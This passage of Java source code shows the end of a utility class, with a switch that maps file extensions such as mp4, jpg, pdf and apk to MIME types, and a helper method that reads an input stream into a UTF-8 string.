            case "mp4": return "video/mp4";
            case "mkv": return "video/x-matroska";
            case "jpg": case "jpeg": return "image/jpeg";
            case "png": return "image/png";
            case "gif": return "image/gif";
            case "pdf": return "application/pdf";
            case "zip": return "application/zip";
            case "apk": return "application/vnd.android.package-archive";
            case "txt": return "text/plain";
            case "json": return "application/json";
            case "doc": case "docx": return "application/msword";
            default: return "application/octet-stream";
        }
    }

    private static String readStream(InputStream is) {
        if (is == null) return "";
        try {
            BufferedReader reader = new BufferedReader(new InputStreamReader(is, StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line).append('\n');
            }
            reader.close();
            return sb.toString();
        } catch (Exception e) {
            return "";
        }
    }
}
